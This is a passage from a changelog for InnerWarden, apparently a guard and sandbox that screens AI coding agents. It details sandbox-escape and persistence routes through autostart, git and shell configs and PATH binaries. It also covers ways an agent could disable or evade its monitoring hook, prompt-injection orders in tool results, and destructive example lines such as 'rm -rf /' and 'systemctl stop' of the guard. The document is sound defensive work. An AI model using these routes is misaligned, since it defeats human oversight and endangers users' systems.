  The scope limits connecting out, not binding nor connections in, so the
  display is not isolated: a program in the jail that binds a display's
  abstract name before that X server starts receives its clients, and an X
  server listening on TCP stays reachable. Only a network namespace of the
  jail's own would close that.
- **A command the jail cannot run exits 127 or 126.** A jailed command that
  is not there exits 127, and one that cannot be run (no permission) 126,
  with `innerwarden contain: cannot run ...`. Before, bubblewrap said
  `bwrap: execvp ...` and the jail exited 1.
- **A Linux jail cannot leave what your session runs at the next login.**
  Every jail showed `~/.config` and `~/.local` writable, so a program in it
  could write `~/.config/autostart/*.desktop`, a systemd user unit and the
  link that enables it, or `~/.config/environment.d`, and the session ran
  it as you, outside the jail, at the next login. Now `~/.config/autostart`,
  `~/.config/systemd`, `~/.config/environment.d`, `~/.config/upstart`,
  `~/.local/share/systemd/user` and `~/.local/share/dbus-1/services` are
  read-only in every jail, made empty first where they are not there, and
  the folders above them cannot be renamed away. The agent's own folders in
  `~/.config` stay writable.
- **A Linux jail cannot leave what your own programs run as you next.**
  Beyond the login folders above, `~/.config` held files your programs run
  the next time they start, with no login: git's config (`core.hooksPath`,
  `core.fsmonitor`, an alias with `!` ran at your next `git`), fish's
  `config.fish` and `conf.d`, neovim's `init.lua`. Now these folders are
  read-only in every Linux jail too, made empty first and pinned like the
  login folders: `~/.config/` `git`, `fish`, `zsh`, `nushell`, `elvish`,
  `xonsh`, `powershell`, `nvim`, `vim`, `tmux`, `direnv`,
  `plasma-workspace` (login and logout scripts) and the startup folders of
  the window managers that keep them there (`i3`, `sway`, `hypr`, `niri`,
  `river`, `labwc`, `openbox`, `lxsession`, `awesome`, `qtile`, `bspwm`,
  `herbstluftwm`); and `~/.local/share/applications` (a launcher there
  takes an installed program's place in the menu) and flatpak's exported
  D-Bus services and launchers (`~/.local/share/flatpak/exports/share`,
  read by the session on Fedora and Mint). Each is covered again under the
  `XDG_CONFIG_HOME` and `XDG_DATA_HOME` of the environment that opens the
  jail, and in each folder of `XDG_DATA_DIRS` inside the home, where the
  jail writes them. `XDG_STATE_HOME` holds nothing that runs.
- **A file where one of those folders belongs refuses the jail**
  (`~/.config/git` a file): before, that place was left unprotected and
  the jail started. So does one the launcher cannot make. The words say
  what to do.
- **A home with stow or a moved disk opens a jail again, except on the
  way to a login folder.** One of the folders covered now (`~/.config/git`,
  `~/.config/nvim`, the others above) reached through a link in
  `~/.config` or `~/.local` no longer refuses the launch: the place the
  link leads to is read-only where the jail shows it, or not shown at all,
  and the jail says in one line that a program in it could still replace
  the link itself; replace the link with the folder to close that. A link
  that leads to nothing, or loops, refuses, with what to make. A link on
  the way to one of the six login folders (`~/.config/autostart`,
  `~/.config/systemd`, `~/.config/environment.d`, `~/.config/upstart`,
  `~/.local/share/systemd/user`, `~/.local/share/dbus-1/services`, or a
  link above them such as `~/.local/share`) still refuses the launch, as
  before: a program in the jail could replace that link with a folder of
  its own, and the session would run at the next login what it put there.
- **Files at the top of `~/.config` that run commands** are read-only in
  every Linux jail too, made empty first: `starship.toml` (a `custom`
  module runs a command at every prompt) and the flags files some
  distributions' Chromium, Chrome, Electron and VS Code launchers read
  (`chromium-flags.conf`, `chrome-flags.conf`, `electron-flags.conf`,
  `code-flags.conf`). The terminals' folders (`kitty`, `alacritty`,
  `wezterm`, `foot`, `ghostty`) and the installers' (`pip`, `uv`) join the
  folders above.
- **The home's folders of programs are read-only in a Linux jail.**
  `~/.local/bin`, `~/.cargo/bin`, `~/bin`, `~/go/bin`, `~/.npm-global/bin`
  and every folder under the home in the `PATH` of whoever opens the jail,
  where the jail shows it: a program left there ran as you, outside the
  jail, the next time you typed its name, and an agent updating itself
  there from inside the jail is the same way out. Update the agent, and run
  `pip install --user` or `cargo install`, outside the jail; inside it use
  a venv or the project. `contain --writable-user-bin` leaves them
  writable, and the jail says in one line what that lets a program in it
  do. A folder of `PATH` that is the project, holds it or lies in it (an
  activated venv's `.venv/bin`, direnv's `node_modules/.bin`, the project
  itself), or a `--rw` path, stays writable: the jail writes it anyway.
  None is made there, so a venv not made yet is made whole in the jail.
  An entry of `PATH` that is a file (left from an old install) no longer
  refuses the jail: it is held read-only as a file.
- **What else runs as you next is read-only too, under the same flag:**
  Python's user site in `~/.local/lib/python3.*/site-packages` (a `.pth`
  file or `usercustomize.py` there runs in every Python you start), each
  toolchain rustup keeps in `~/.rustup/toolchains` (its `cargo`, its
  `rustc` and the libraries `rustc` loads, which the `~/.cargo/bin`
  proxies run) and what each link in a folder of programs leads to where
  the jail writes it (Claude Code's own version in
  `~/.local/share/claude/versions`, a pipx or uv tool's whole venv). In
  every jail, and not lifted by the flag: `~/.cargo/env` (and its fish and
  nu forms, which the shell startup files rustup edits source),
  `~/.cargo/config.toml` and `~/.cargo/config` (a `rustc-wrapper`, a
  `runner`, an alias), and rustup's `settings.toml` where it is there.
  Where neither of cargo's two config files is there, `config.toml` is
  made empty and readable and `config` empty with no permission at all;
  where one is there, the other is made empty with no permission. Never as
  a second name of the other: cargo on the host cannot open the one made,
  so it reads your config (or the empty one) as before and warns of
  nothing new, and an edit of `config.toml` during the jail (`sed -i`)
  leaves no stale `config` behind.
- **A Linux jail leaves empty folders in `~/.config` and `~/.local`.**
  Each place the launcher makes so the jail cannot stays on the host,
  empty, after the jail ends. In a new home, measured: 35 folders in
  `~/.config` (and `~/.config/innerwarden`), 16 in `~/.local` with the
  folders above them (on a host with one Python), `~/.cargo/bin`, and 10 empty files (5 at the top of
  `~/.config`, 5 in `~/.cargo`). Two of those files are cargo's
  `config.toml` and `config`, one or both with no permission at all
  (above): a root that reads your cargo folder (`sudo -E cargo`, which
  keeps your `HOME`) finds both, warns that both exist, reads the empty
  one and loses the alias in yours; remove the empty one, or run cargo
  without `sudo`. Nothing takes them away, so no jail that ends can
  take away a place another jail of the same home still shows read-only.
  To link a folder of your dotfiles in their place (`ln -s
  ~/dotfiles/nvim ~/.config/nvim`), remove the empty one first. A jail
  never opens without its read-only places: one still missing when the
  launch is ready (removed while it planned) refuses the launch, and it
  says to run the command again. A Ctrl-C, a hangup or a `kill` of the
  launcher (`kill -INT` too, sent to the launcher alone) ends the jail
  first. An OpenClaw jail (`--agent openclaw`) now makes the places that
  are not there and holds them read-only too; before, with
  `~/.config/git` absent, git's config, fish's startup file, an
  autostart entry and `~/.cargo/env` written in it reached the host.
- **The line said of a stowed folder names where the link leads**
  (`~/.config/git goes through ~/dotfiles/git`), not the link again.
- **Limits.** A link inside one of those folders that leads to a place the
  jail writes (`~/.config/git/config` a link into `~/.cache`) stays
  writable there. Not closed, and still writable in a jail: bash's
  completions (`~/.local/share/bash-completion`), neovim's site plugins
  (`~/.local/share/nvim/site`), VS Code's `settings.json` and other
  editors' settings in `~/.config`, direnv's allow list
  (`~/.local/share/direnv/allow`), Jupyter's kernels
  (`~/.local/share/jupyter/kernels`), a new toolchain folder in
  `~/.rustup/toolchains` (a project's `rust-toolchain.toml` that names it
  runs it), cargo's and rustup's files when `CARGO_HOME` or `RUSTUP_HOME`
  name another folder, and the project's own `.git/hooks` and files (the
  jail writes the project). Still writable too: a `.pth` file in the user
  site of a Python the host does not have yet (no folder of it is held),
  a new file in `~/.local/share/claude/versions` (only the version a link
  runs is held), and a `build.rs` in cargo's `registry/src` (sources
  cargo builds the next time).
- **A report that connects as the jail ends is written or counted.** The
  launcher closes the record socket's backlog before its last look at it,
  so a connect that found the socket's name before it was removed is
  refused instead of being queued after that look and dropped unseen.
- **No jail shows your `~/.claude` writable any more.** That folder carries
  the settings that wire the guard's hook, and a program in a jail could
  take the hook out, turn hooks off with a `settings.local.json` of its
  own, or swap a link there for a file. Each project now has a `~/.claude`
  of its own, a folder of the launcher's beside its records: on Linux it is
  bound at `~/.claude`, on macOS Claude Code is pointed at it with
  `CLAUDE_CONFIG_DIR` and the sandbox denies writing yours, your
  `~/.claude.json` and the CLI the guard's hook runs. Your settings are
  read-only copies in it, and a jail does not start where yours or the
  project's may turn the hook off or cannot be read (a link, not JSON, over
  4 MiB, `disableAllHooks` other than `false`, hooks in a form it does
  not read). [Claude Code's state in a jail](docs/features.md).
- **The proxy settings are passed by their exact names.** `innerwarden
  contain` handed in any variable whose name ended in `_PROXY`. It now hands
  in `HTTP_PROXY`, `HTTPS_PROXY`, `FTP_PROXY`, `ALL_PROXY` and `NO_PROXY`,
  in capitals or lowercase, and no other `*_PROXY` name.

### Release checks

- **A corpus of attacks the guard's authors did not write.** The release
  suite now judges the injected text and attack calls of AgentDojo v1.2.2's
  `important_instructions` tasks, the shell lines of small models poisoned
  with a public recipe, and benign controls from the same sources. Its first
  reference records today's misses and false positives as they are: most of
  the injected AgentDojo text is allowed when judged on its own, and most
  false positives are payments and direct messages the user asked for. The
  end to end results through the proxy and the hook are in
  `crates/agent-guard/corpus/external-2026-11/RESULTS.md`.
- **A pull request cannot loosen the guard against main.** On a pull request
  that touches the guard, CI judges every corpus line, plus rewritten
  variants of each malicious shell line, with main's guard and the branch's,
  and fails when main stops a line the branch does not. A line marked
  `must_refuse` can never be waived; a benign line passes only with a dated
  entry saying why it is harmless.

### What this costs

In `guard` and `kill`, an MCP server that keeps ordinary data at a location
named like a credential store has that read refused; reading it is your
call, as reading a credentials file in the shell is.

A line that pipes text it does not write out into a shell is held for
review. A jailed agent that needs a proxy variable under any name other than
the five above needs `--pass-env` with its name.

## 1.6.15 - 2026-11-20

Codex CLI, Gemini CLI and Hermes Agent are screened through their own hooks,
not only on their MCP side: their shell commands and changes to privileged
files are judged before they run. Under an enforcing hook, a line with a part
the guard cannot read is held for review instead of allowed. The MCP proxy
pins each tool's
definition and holds one a server changes, adds or may have renamed until you
approve it. The AI Jail hands in only what a shell needs of your environment.
The guard still reads the text of a command, and what it does not see is
written down: [Where this ends](docs/features.md#where-this-ends).

### Agents

- **Codex CLI, Gemini CLI and Hermes Agent are screened through their own
  hooks.** `innerwarden agents connect codex`, `gemini` or `hermes` now wires
  the guard into the agent's own pre-tool hook: Codex `PreToolUse` in
  `~/.codex/hooks.json`, Gemini `BeforeTool` in `~/.gemini/settings.json`,
  Hermes `hooks.pre_tool_call` in `~/.hermes/config.yaml`. Their shell
  commands and their changes to privileged files (Codex `apply_patch`; Gemini
  `write_file` and `replace`; Hermes `write_file` and `patch`) are judged
  before they run,
  beside the MCP proxy that already carried Codex's and Gemini's MCP servers.
  Gemini's reads (`read_file`, `read_many_files`, `glob`, `grep_search`) and
  Hermes' (`read_file`, `search_files`) are judged by the secret rules Claude
  Code's reads are. A refusal and a call the hook cannot read are recorded.
  Your own hooks keep their place. Codex runs a hook only once it trusts it,
  and connect asks Codex to; Hermes skips a hook nobody approved, and connect
  records the approval in `~/.hermes/shell-hooks-allowlist.json`.
  `innerwarden agents disconnect <agent>` takes it out again.
- **What was measured, on which agent, is said.** Codex: measured on Linux
  with Codex CLI 0.170.0 and on macOS with Codex CLI 0.167.2; needs 0.166.0
  or later (older ones send the session's folder, not the command's). Hermes:
  measured through Hermes Agent v0.23.1's own hook runner (`hermes hooks
  test`), not in a full chat; needs v0.22.5 or later. Gemini CLI: judged only
  by its payload, not on a running Gemini, which needs a Google login; needs
  0.26.0 or later. `agents connect` and `innerwarden status` print the same
  lines.
- **Their enforcing hooks fail closed.** On Linux and macOS an enforcing Codex
  or Gemini hook line runs the guard inside a small `/bin/sh` script, and the
  Hermes entry carries `fail_closed: true` in enforce, so a guard that is
  missing, killed or out of time refuses the call. A monitor line never
  refuses, and on Windows the line is the program alone.
- **Hermes: code and typed text are judged as what they are.** The Python
  `execute_code` runs is judged as `python3 -c`, and text `process_manage`
  types into a running process as a shell line. In enforce, a `terminal`
  command that only starts a shell, a language or a database client, waiting
  for input, is refused. A `terminal` command is judged in the `workdir` it
  names. Not screened: Hermes' other tools (the browser, its MCP servers).
- **Codex: a shell left waiting for input is refused in enforce.** Codex
  types into a running command through `write_stdin`, which runs no hook, so
  in enforce a shell call that starts a shell, a language or a database
  client with nothing to run (`bash`, `python3`, `psql`) is refused. Not
  screened: Codex's `write_stdin` and `tool_search`.
- **An agent cannot switch its own hook off.** Under an enforcing hook, an
  agent that disconnects or lowers its own hook from its shell is refused,
  and so is starting Codex with `--disable hooks` or a `-c` override of its
  hooks, Hermes with `--safe-mode` or `--ignore-user-config`, or any of them,
  Gemini CLI included, with a variable that moves the folder its hook is in
  (`CODEX_HOME`, `HERMES_HOME`, `GEMINI_CLI_HOME`).
- **Writes to the Goose, Hermes and aider settings are refused**
  (`~/.config/goose/config.yaml`, `~/.hermes/config.yaml`,
  `~/.aider.conf.yml`), as writes to the other agent settings are.
- **An AI agent with its own Linux account records in the folder InnerWarden
  Pro gives it.** Where `sudo innerwarden-ctl agent-user add <account>` on the
  Pro install made `/var/lib/innerwarden-agents/<account>/` and an
  `[accounts."<account>"]` entry in `/etc/innerwarden/guard.toml`, the CLI
  running as that account records its decisions there, so Pro reads them
  without the account joining the `innerwarden` group, which reads every
  member's decisions. The account is read from its uid, never from the
  environment, the entry wins over `IW_GRAPH_FILE`, and the folder and its
  parent are checked before any write. Without an entry nothing changes, and
  `innerwarden status` names the command.
- **`innerwarden status` counts only the agent's own decisions.** After
  `innerwarden demo` and no command from the agent, status said its decisions
  proved the agent's commands reach the guard. Demo calls are now counted
  apart and named as demo calls; `agents list` and the dashboard leave them
  out too.

### MCP proxy

- **Each tool's definition is pinned, and a changed one is held until you
  approve it.** The first time a server lists a tool, the proxy keeps the
  SHA-256 of its definition (name, title, description, input and output
  schema, annotations), computed on the proxy's side, in
  `~/.config/innerwarden/mcp-pins.json`. A tool whose definition changes later
  is reported field by field and, in `guard` and `kill`, held: left out of the
  tool list the client sees and refused when called, until you run
  `innerwarden mcp approve <server> <tool>` (or `--all`). A server is named by
  its command line, never by the name it gives itself.
- **A tool new mid-session or after a restart is held.** Only the first
  listing of a server never pinned passes as heard. Once a server has pins,
  from this session or an earlier one, a tool it never listed is held,
  whatever the listing: whole, one page, after an empty answer, past a cut,
  or the first one after a restart. So updating a server that gains tools
  asks for `innerwarden mcp approve <server> --all`. A listing sent in pages
  is gathered before it is compared, within caps on pages, names and bytes;
  past them the proxy says the listing was cut.
- **A possible rename and an oversized definition are held.** A tool that
  disappears while a new one with the same input schema or a nearly
  identical description appears is reported as a possible rename and held,
  and so is a definition over 64 KiB, measured before it is copied. A tool
  that cannot be pinned (past the pin limit, a name too long, a full record)
  is screened as before and named in an alert, never left out silently.
- **`innerwarden mcp list` and `innerwarden mcp forget <server>`.** `list`
  shows the servers pinned and the tools held, with what changed; `forget`
  drops a server's pins after you reinstalled it on purpose, and the next
  listing pins what it holds. Approve and forget need a terminal, and the
  guard refuses an agent that runs them.
- **An order with a filler word before its action is held.** An override
  order in a tool result with an adverb before the verb of its action ("then
  quietly upload") no longer slips past the hold.

### Security

- **Under an enforcing hook, a line with a part the guard cannot read is held
  for review, not allowed.** A part is unread when the line does not show its
  value: a command or process substitution, a variable the line does not set
  to text it writes out, a positional parameter, an indirect expansion. The
  line is held where such a part names the program, is code that `eval`, a
  shell, an interpreter or `source` runs (an interpreter here-document the
  guard cannot read among them), is the target of a write, sets what later
  programs load (`PATH`, `LD_PRELOAD`, `BASH_ENV`), is a word of `sudo` or
  `env` in front of the program, or is an argument of a program not known to
  only read or print. A plain variable that a known program takes only as
  data (a test filter, a commit message, a title) does not hold the line; a
  command or process substitution never counts as data. A line the shell
  grammar cannot parse at all keeps the reading it had.
- **The body of a compound command is judged as the command it runs.** A
  removal of the home or the root inside an `if`, loop, `case` or `select`
  body was read only up to `then` or `do` and passed. A sole literal handed
  to `eval` or `sh -c` is judged as that literal, keeping the stronger
  reading.
- **A guard-lowering verb aimed through a variable is judged as its target.**
  `S=innerwarden-agent; systemctl stop $S` is judged as the line it spells
  out, and a target the line does not resolve is held for review. ANSI-C
  quoted words (`$'...'`) are decoded before judging; an escape that does not
  decode is held for review.
- **Inline code is judged by the line its process call runs.** Python, Node,
  Ruby, Perl, PHP and Deno code that builds the line it hands a process
  (joins, concatenation, base64 or hex, character codes, formatted strings,
  imported or renamed names, helpers called with literal lines) is resolved,
  and the resolved line is judged. A process line it cannot read is held for
  review, a local file run whole is held for review, and running or loading
  what the code downloaded is refused. Perl's `-M` and `-m` no longer hide
  `-e` code. A here-document of interpreter code that writes a cron or sudoers
  file is refused, like the inline form.
- **A shell line handed to `find -exec` or fed by `xargs` is judged by the
  names it is handed.** One that removes the names the search binds to it
  counts as a removal of the folder the search starts from.
- **Removing any place the installers write is refused.** `rm -rf
  /usr/local/lib/innerwarden/` was allowed, and so were `rm` and `mv` of
  the guard's run-time folder, its systemd units and the links that enable
  them, its sudo rules, its audit rule, the boot setting of the kernel layer,
  its launchd jobs on macOS and the licence text of the packages. Each is now
  refused as the guard's binaries and configuration already were.
- **A `pkill -f` is judged by what its pattern matches.** The pattern is
  matched against the command lines the guard's own processes run with: one
  that spells the guard's name another way (`[i]nnerwarden-agent`) is now
  refused, and one that matches none of them (`pkill -f
  innerwarden-agent-guard`, a test run of the crate) is no longer refused for
  the words it holds.
- **A `bpftool` detach of the guard's programs is refused.** `bpftool net
  detach` or `cgroup detach` naming the guard's pinned path or name is
  refused; one that names neither is held for review, as the text cannot
  tell whose program it takes off.

### AI Jail

- **The AI Jail lets in only what a shell needs of your environment.**
  `innerwarden contain` took out the variables whose name looked like a
  credential, so a secret under any other name (a `DATABASE_URL` holding a
  password, `STRIPE_SK`) reached the jailed command. It now hands in only
  `PATH`, `HOME`, `USER`, `LOGNAME`, `SHELL`, `LANG`, `LC_*`, `TERM`,
  `TZ`, `TMPDIR`, `COLORTERM` and the proxy settings (`*_PROXY`,
  `NO_PROXY`), on Linux with or without `--identity` and on macOS, and names
  every variable it kept out (never a value). The cost: an agent that read
  any other variable from the environment (its API key, `CLAUDE_CONFIG_DIR`,
  `EDITOR`, a loader variable) now needs `--pass-env NAME` for each.
- **A jail the kernel will not start says why, and nothing runs unjailed.**
  A Linux host whose kernel refuses an unprivileged user namespace
  (`kernel.unprivileged_userns_clone = 0`, `user.max_user_namespaces = 0`, a
  container's policy) gets the reason and the setting that resolves it, and
  the dashboard no longer says the jail is ready there. Under InnerWarden
  Pro's Execution Gate, a jail whose launcher dies before the gate answers
  starts nothing, and the gate's refusal is reported; before, nothing ran and
  nothing said why.

### Hook

- **A tool result past 1 MiB is recorded, not refused.** A PostToolUse call
  longer than the 1 MiB the hook reads (a `Read` or `Edit` of a large file)
  has already run: it is now recorded from its first 1 MiB, with the tool
  name and path read from its top-level fields, instead of being refused with
  a blocking error. A PreToolUse call past the cap is still refused in
  enforce.
- **OpenClaw says when a call was cut.** An OpenClaw tool call past 1 MiB was
  cut there without a word. It is now never judged on the part that was
  read: it is refused in enforce, and said to have gone unscreened in
  monitor.

### Fixed

- **Text that interpreter code only edits, writes or prints is not a
  command.** `python3 - <<'EOF'` that edits a file with `s.replace(old,
  new)`, where the strings hold `rm -rf -- "$dir"/x`, was refused as a
  removal. In Python, Node and Ruby code, only the line a process call runs
  now counts; a string that reaches a process, runs code where it stands (an
  f-string, a Ruby backquote, a tagged template) or passes through anything
  the reader cannot follow keeps its refusal, and the guard's own words and
  startup files are still read in the whole line. A string that names a place
  outside the tree (a startup, cron, sudoers or systemd file) is still read.
- **Inline code that runs a literal harmless line is no longer refused for
  naming the call** (`os.system('clear')`, `shell_exec('ls')`).
- **A quoted folder-query tool after an install or a `cd` runs.**
  `"$(npm bin)/jest"` was refused when the only thing before it on the line
  was a package-manager install or a `cd` into a project folder. Anything
  that writes, copies, links or changes the path first keeps the refusal, and
  the refusal now names the way out that works.
- **`innerwarden check '<line>'` is judged as the check it is,** not as the
  line it inspects, when nothing else runs on the line. The `eval` completion
  idiom is accepted only for a bare substitution of the tool and its words.
- **A folder that only shares the guard's name is no longer taken for the
  guard's program,** and `curl`'s insecure check no longer reads across a
  line break.
- **The CLI says what it can see.** `agents list` no longer calls the
  Execution Gate off when it cannot be seen from a shell; the restart notice
  says why a restart is needed and how, for each connected agent;
  `innerwarden status` names InnerWarden Community instead of "this edition";
  and on macOS the agent process scan lists processes instead of always
  answering that it does not know.
- **A long line is parsed once.** A 64 KiB `python3 -c` line was parsed by
  the shell grammar 19 times in one check, 5 to 8 ms each in a release
  build; it is now parsed once.
- **Dependencies:** regex-automata 0.4.18, fancy-regex 0.20.2, xattr 1.7.0,
  tokio 1.54.1, ureq 3.5.2.

### What this costs

Some ordinary lines are held under an enforcing hook, and the hold says why.
A line whose program, write target or arguments come from a substitution or
from a variable the line does not set is held for review unless the program
only reads or prints, or takes the value only as data. A Codex shell call or
a Hermes `terminal` command that only opens a shell, a language or a database
client is refused in enforce. An agent
in the AI Jail that reads any variable outside the short list above needs
`--pass-env` with its name. Behind the MCP proxy in `guard` or `kill`, a
server updated to one with more tools, or one that changes a tool's
definition, has those tools held until you run `innerwarden mcp approve`. An
enforcing Codex, Gemini or Hermes hook refuses every call once the
innerwarden program is gone: run `innerwarden uninstall` before removing the
package, or take the hook out of the agent's settings by hand.

### Upgrading

`innerwarden upgrade` rewires the Claude Code hooks with the new binary, as
it does since 1.6.14. It does not add the new Codex, Gemini or Hermes hooks:
a Codex or Gemini CLI connected by an earlier version keeps only its MCP side
until you run `innerwarden agents connect codex` or `gemini` again, and
Hermes Agent is connected with `innerwarden agents connect hermes`. Pins
start empty, so the first listing of each MCP server after the upgrade is
pinned as heard and asks for no approval.

The guard reads text, and its limits are listed in `docs/features.md`, under
[The guard and its own switches](docs/features.md#the-guard-and-its-own-switches).
The boundary there is the host: on Linux, InnerWarden Pro's Execution Gate,
armed for an agent, decides in the kernel which programs that agent's
processes may start, whatever the command line says. It is off until you arm
it.

## 1.6.14 - 2026-11-19

The guard reads more of what a line hands a shell, and more of the files an
agent could write itself a way back in through. A command inside `sh -c` is
judged by every rule, as if typed; every shell write of the login, sudo,
account, scheduled-job and stored-credential files is refused; and the MCP
proxy reads what a tool call hands a shell on its input. An enforcing Claude
Code hook now refuses when its program is gone, and `innerwarden demo` sends
known risky calls through each connected agent's own guard path and shows what
was refused. The guard still reads the text of a command, and what it does not
see is written down: [Where this ends](docs/features.md#where-this-ends).

### Security

- **A command handed to a shell is judged by every rule.** A destructive
  command inside `sh -c`, `bash -c` or another shell was judged only by the
  download rules; it now gets the verdict the same command typed directly
  gets. The value a `-c` variable may hold is read in the order the shell runs
  it, every value it may hold is judged, and one set at run time (by `read`,
  `printf -v` or `mapfile`, under `||`, in a subshell, a function, a `trap`
  or a loop) is held for review. Aliases are read as written and as resolved,
  so `alias rm=true; rm -rf /` stays refused; a function call runs its body
  with the call's arguments; `command` and `builtin` forms, `coproc` groups,
  namerefs (a write through `declare -n` is a write to its target), `wait -p`
  and `getopts` names are read as bash reads them; and the code option of
  programs that take code (`gdb`, `osascript`, `psql`, `pwsh` and their kin)
  is read as code.
- **Every shell write of the login, sudo, account, scheduled-job and
  stored-credential files is refused.** `authorized_keys`, the sudo rules, the
  account files, crontabs and stored cloud or registry credentials are refused
  in every shell form (a redirection, `tee`, `sed -i`, `cp`, `mv`, `ln`,
  `install`, `dd`, `truncate`, through a variable or a link the line made), as
  the direct form already was, and so is inline interpreter code that writes
  `authorized_keys` or the sudo rules. Every shell write of the SSH client
  configuration is refused. Reading these files is unchanged, and files that
  only share the name elsewhere are not matched.
- **A startup file replaced from content the guard cannot see is held for
  review.** Replacing or appending to a shell startup file, or creating a user
  service or login item, from a copy, a link, a fetched variable or a
  here-document with a substitution in it is held for review; content the
  line shows is judged as before. A copy from the account or cron files is
  read as a read of them.
- **Inline interpreter code that wipes a home or writes an agent's settings
  is refused.** Python, Node, Ruby, Perl, PHP or Lua code, in a here-document
  or with `-c`, that writes, truncates, removes, moves or links an agent's
  settings is refused, and so is inline code that removes a whole home or the
  root. A scoped cleanup under the home stays allowed.
- **A write through a link the line made reaches its target.** A write or a
  removal through a symbolic link, a hard link or a `cp -s` or `cp -l` copy
  the same line made is judged against what it leads to.
- **Fetched payloads are read in more of the forms that run them.** A download
  run through arithmetic or a subscript, a brace-expanded command word,
  `time`, `stdbuf` or `nice` with glued values, `go run`, `go generate` or
  `go test` of fetched source, or used as a program name gets the verdict of
  its direct form. A download fed to a local shell script (a pipe, a process
  substitution or a here-string) is held for review.
- **A key is followed through the names a line builds for it.** A private key
  name built from the public key's name (parameter operators, `basename`,
  `dirname`, `sed`, `cut`, or a substitution that cannot be worked out on a
  variable under `~/.ssh`) is read as the private key. A recursive search of
  the home or a broad root for the start of a credential (cloud and token
  prefixes, private key headers), also through `find -exec grep` and `rg`, is
  refused. `.npmrc`, `.pypirc` and Docker and cloud CLI settings are judged
  by the project, as `.env` is.
- **The container runtime is refused however it is reached.** The rule on a
  container that hands an agent the host now covers the per-user runtime
  sockets (rootless Docker, Podman, colima, Lima, OrbStack, Rancher Desktop)
  and the other clients that reach one (`curl --unix-socket`, `socat`,
  `nc -U`, `DOCKER_HOST`, `docker -H`, `podman --url`, `ctr`, `nerdctl`,
  `crictl`). Ordinary container work (`docker ps`, `run`, `build`,
  `compose`) is unchanged.
- **A removal is judged by the root a search hands it.** `find` with `-exec`,
  `-execdir` or `-ok` handing what it finds to `rm`, `shred`, `unlink`,
  `truncate`, `dd` or to a shell whose `-c` line removes it is judged as a
  removal of the folder `find` starts from: the home, `~/.ssh`, the root,
  system folders and the guard's places are refused, a project cleanup is
  not. `xargs` feeding a recursive removal from a listing of a protected
  place is refused, and from input the guard cannot read is held for review.
  `/Users` is a system folder, as `/home` is.
- **Killing every process, or init, is refused,** and so is `systemctl` with a
  power target or `-H`.
- **A rewrite of InnerWarden Pro's kernel maps is refused.** A `bpftool` write
  to the guard's maps named by path or by name is refused; one named by a
  numeric id is held for review.
- **The MCP proxy reads what a tool call hands a shell.** A command handed to a
  shell on its input and a `bash -c` line inside a call's arguments are judged
  as command lines. Input to a shell past 64 KiB is judged within that cap and
  the call is held for review. Orders aimed at the model inside a tool result
  are flagged, and an override order followed by an action is held however it
  is quoted or fenced. A tool result cut at the cap raises a partial-read
  alert.
- **An enforcing Claude Code hook refuses when its program cannot run.** On
  macOS and Linux, a hook in enforce or `--block-review` ends in a short shell
  tail, so a hook whose program is gone or dies refuses the call instead of
  letting it through. Monitor never refuses, and Windows gets no tail.
- **The hook reads at most 1 MiB of a tool call,** the same cap as OpenClaw's
  path. A longer call is not read and never let through quietly: it is
  refused in enforce, and said to have gone unscreened in monitor.
- **The AI Jail keeps exported credentials out of the jailed command's
  environment.** `innerwarden contain` takes out the variables whose name
  says they hold a credential (`OPENAI_API_KEY`, `AWS_SECRET_ACCESS_KEY`,
  `GITHUB_TOKEN` and other names ending in `_API_KEY`, `_TOKEN`, `_SECRET`,
  `_PASSWORD` and the like), on Linux with or without `--identity` and on
  macOS, and names the ones it took out. `--pass-env NAME` hands one in, for
  an agent that needs its own key. It goes by the name: a secret under any
  other name (a `DATABASE_URL` that holds a password) still reaches the jail.

### Added

- **`innerwarden demo`.** Sends a few known risky calls (a download piped to a
  shell, a read of an SSH key, a write of agent settings, a home wipe inside
  `bash -c`, an MCP call) through the guard path each connected agent really
  uses, and shows what was refused. Nothing is run. Each demo call is recorded
  and marked as a demo; only its alert and second opinion are skipped.
- **`innerwarden upgrade` rewires the hooks with the new binary,** keeping the
  mode of every hook half, and the first hook run of a new version rewires
  once, so an upgrade brings the wiring of the version it installs. A rewire
  never points a hook at a `cargo` build or at a binary other than the
  installed one, and one that fails says the step to take by hand.
- **The record keeps a refused or reviewed command whole,** up to 8192
  characters with a mark where it is cut, beside its short label. Masking now
  also covers passwords in URLs, `--password` and `--token` followed by a
  space, the `-p` of `mysql` and `sshpass`, `-u user:password` for `curl` and
  `wget`, and Basic authorization headers.
- **An agent account the shared record refuses keeps its decisions in its own
  home.** Where InnerWarden Pro's shared record is installed and the agent
  runs as a Linux account outside its group, its decisions go to a private
  record in that account's home instead of being lost, and `innerwarden
  status` says so: Pro does not see them, and the account can edit them.
- **`innerwarden status` judges every hook line.** Every InnerWarden hook is
  judged, per event and matcher: a file-tool, read-tool or result hook whose
  program is gone beside a Bash hook that runs is reported off, with the tools
  it leaves unscreened, and the dashboard says the same. A hook line written
  by hand is reported with the line, a bare program name found on this PATH
  (a hook's or an MCP proxy wrapper's) is "could not tell", and "an agent is
  running" comes from the process scan.
- **A timeout on the Claude Code hook line.** `innerwarden install` and
  `agents connect` write a 50 second `timeout` on each InnerWarden hook line,
  above the 45 seconds the hook takes at most with a second opinion; without
  one Claude Code waits 600 seconds for a hook. An operator's own `timeout`
  is kept, background setup writes none, and `innerwarden status` says how
  long Claude Code waits for the hook.

### Fixed

- **Everyday developer lines are no longer refused.** `grep` with `eval` as a
  quoted pattern; `python3 -c` that imports `os`; a settings fixture written
  under a throwaway `HOME` the same line made. A recursive read of the whole
  home is held for review instead of refused; a hunt for a credential prefix
  or a key marker in it is still refused.
- **The guard's name in a path is no longer refused.** `cd ~/innerwarden/x`,
  and removing a scratch file that shares a name with one of the guard's, now
  run: the guard's own files are held by their real places (its config and
  data folders, the installed binary, the hook in agent settings), and a
  disable verb and its target must be in the same command. Removing the
  guard's folders through `find` from a folder above them is still refused.
- **`curl -K` is no longer read as `curl -k`.** An options file the guard does
  not read is held for review with that reason; one it reads without
  `insecure` is allowed. A search pattern that only feeds later data stages
  is read as data, and the line `xargs` builds from literal words is judged.
- **A key used to authenticate inside a shell line gets the verdict of the
  direct line** (`ssh -i`, `scp -i`, `sftp -i`, `rsync -e 'ssh -i'`,
  `ssh-add`), in `sh -c` and in an MCP tool call. Copying or showing a key
  stays refused, and options that read commands or settings from a file are
  never read as key use.
- **A tool result that only quotes an order to the model passes;** it was
  withheld.
- **A busy machine no longer runs the hook out of time.** The hook's ten
  seconds count the screening, not time spent waiting for a CPU while other
  work runs (on Linux, read from the kernel), under a limit of 25 seconds on
